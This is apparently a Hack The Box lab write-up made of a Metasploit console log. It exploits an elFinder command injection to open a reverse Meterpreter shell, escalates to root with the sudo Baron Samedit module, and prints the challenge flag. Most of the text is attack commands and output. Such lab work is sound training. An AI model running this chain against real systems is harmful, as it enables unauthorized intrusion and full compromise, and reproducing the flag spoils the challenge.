created a session using elfinder_archive_cmd_injection exploit. using the session created by the elfinder to run the sudo_baron_samedit that has Ubuntu 20.04 x64 as one of its targets to privilage escalate. 

```shell

msf6 exploit(linux/http/elfinder_archive_cmd_injection) > run
[*] Started reverse TCP handler on 10.10.14.4:4444 
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target appears to be vulnerable. elFinder running version 2.1.53
[*] Uploading file AliQUDnO.txt to elFinder
[+] Text file was successfully uploaded!
[*] Attempting to create archive LOZyWXNN.zip
[+] Archive was successfully created!
[*] Using URL: http://10.10.14.4:8080/evsD5uQwrD3SGVX
[*] Client 10.129.253.47 (Wget/1.20.3 (linux-gnu)) requested /evsD5uQwrD3SGVX
[*] Sending payload to 10.129.253.47 (Wget/1.20.3 (linux-gnu))
[*] Command Stager progress -  53.04% done (61/115 bytes)
[*] Command Stager progress -  72.17% done (83/115 bytes)
[*] Sending stage (1017704 bytes) to 10.129.253.47
[+] Deleted AliQUDnO.txt
[+] Deleted LOZyWXNN.zip
[*] Meterpreter session 1 opened (10.10.14.4:4444 -> 10.129.253.47:59378) at 2025-08-16 14:37:41 +0300
[*] Command Stager progress -  83.48% done (96/115 bytes)
[*] Command Stager progress - 100.00% done (115/115 bytes)
[*] Server stopped.

meterpreter > ls
Listing: /var/www/html/files
============================

Mode              Size  Type  Last modified              Name
----              ----  ----  -------------              ----
100664/rw-rw-r--  0     fil   2020-01-25 17:09:50 +0300  .gitkeep
040755/rwxr-xr-x  4096  dir   2022-05-16 16:54:30 +0300  .quarantine
040777/rwxrwxrwx  4096  dir   2022-05-16 16:54:30 +0300  .tmb
040775/rwxrwxr-x  4096  dir   2022-05-16 16:54:30 +0300  .trash
100600/rw-------  191   fil   2025-08-16 14:37:28 +0300  zieSigRJ
100600/rw-------  191   fil   2025-08-16 14:37:27 +0300  zieobNbT
100600/rw-------  191   fil   2025-08-16 14:37:26 +0300  zik6ayNW

meterpreter > cd root/
[-] stdapi_fs_chdir: Operation failed: 13
meterpreter > shell
Process 1516 created.
Channel 1 created.
whoami
www-data
meterpreter > sysinfo
Computer     : 10.129.253.47
OS           : Ubuntu 20.04 (Linux 5.4.0-110-generic)
Architecture : x64
BuildTuple   : i486-linux-musl
Meterpreter  : x86/linux

msf6 exploit(linux/http/elfinder_archive_cmd_injection) > sessions

Active sessions
===============

  Id  Name  Type                   Information              Connection
  --  ----  ----                   -----------              ----------
  1         meterpreter x86/linux  www-data @ 10.129.253.4  10.10.14.4:4444 -> 10.1
                                   7                        29.253.47:59378 (10.129
                                                            .253.47)

msf6 exploit(linux/local/sudo_baron_samedit) > sessions

Active sessions
===============

  Id  Name  Type                   Information              Connection
  --  ----  ----                   -----------              ----------
  1         meterpreter x86/linux  www-data @ 10.129.253.4  10.10.14.4:4444 -> 10.1
                                   7                        29.253.47:59378 (10.129
                                                            .253.47)

msf6 exploit(linux/local/sudo_baron_samedit) > set session 1
session => 1
msf6 exploit(linux/local/sudo_baron_samedit) > options

Module options (exploit/linux/local/sudo_baron_samedit):

   Name         Current Setting  Required  Description
   ----         ---------------  --------  -----------
   SESSION      1                yes       The session to run this module on
   WritableDir  /tmp             yes       A directory where you can write files.


Payload options (linux/x64/meterpreter/reverse_tcp):

   Name   Current Setting  Required  Description
   ----   ---------------  --------  -----------
   LHOST  10.171.191.54    yes       The listen address (an interface may be specif
                                     ied)
   LPORT  4444             yes       The listen port


Exploit target:

   Id  Name
   --  ----
   0   Automatic



View the full module info with the info, or info -d command.

msf6 exploit(linux/local/sudo_baron_samedit) > set LHOST 10.10.14.4
LHOST => 10.10.14.4
msf6 exploit(linux/local/sudo_baron_samedit) > set LPORT 1234
LPORT => 1234
msf6 exploit(linux/local/sudo_baron_samedit) > run
[*] Started reverse TCP handler on 10.10.14.4:1234 
[!] SESSION may not be compatible with this module:
[!]  * incompatible session architecture: x86
[*] Running automatic check ("set AutoCheck false" to disable)
[!] The service is running, but could not be validated. sudo 1.8.31 may be a vulnerable build.
[*] Using automatically selected target: Ubuntu 20.04 x64 (sudo v1.8.31, libc v2.31)
[*] Writing '/tmp/ErtqAYc.py' (763 bytes) ...
[*] Writing '/tmp/libnss_/itCrLU .so.2' (540 bytes) ...
[*] Sending stage (3045380 bytes) to 10.129.253.47
[+] Deleted /tmp/ErtqAYc.py
[+] Deleted /tmp/libnss_/itCrLU .so.2
[*] 
[*] Alternative exploit target(s) exist for this OS version:
[*] 2: Ubuntu 20.04 x64 (sudo v1.8.31, libc v2.31) - alternative
[*] Run `set target <id>` to select an alternative exploit script
[+] Deleted /tmp/libnss_
[*] Meterpreter session 2 opened (10.10.14.4:1234 -> 10.129.253.47:44866) at 2025-08-16 14:49:20 +0300

meterpreter > shell
Process 1913 created.
Channel 1 created.
whoami
root
cd root
ls
flag.txt
snap
cat flag.txt
HTB{5e55ion5_4r3_sw33t}
exit
meterpreter > ls
Listing: /tmp
=============

Mode              Size  Type  Last modified              Name
----              ----  ----  -------------              ----
100755/rwxr-xr-x  207   fil   2025-08-16 14:37:27 +0300  aeDHWYRY

meterpreter > sysinfo 
Computer     : 10.129.253.47
OS           : Ubuntu 20.04 (Linux 5.4.0-110-generic)
Architecture : x64
BuildTuple   : x86_64-linux-musl
Meterpreter  : x64/linux
meterpreter > shell
Process 1942 created.
Channel 2 created.


```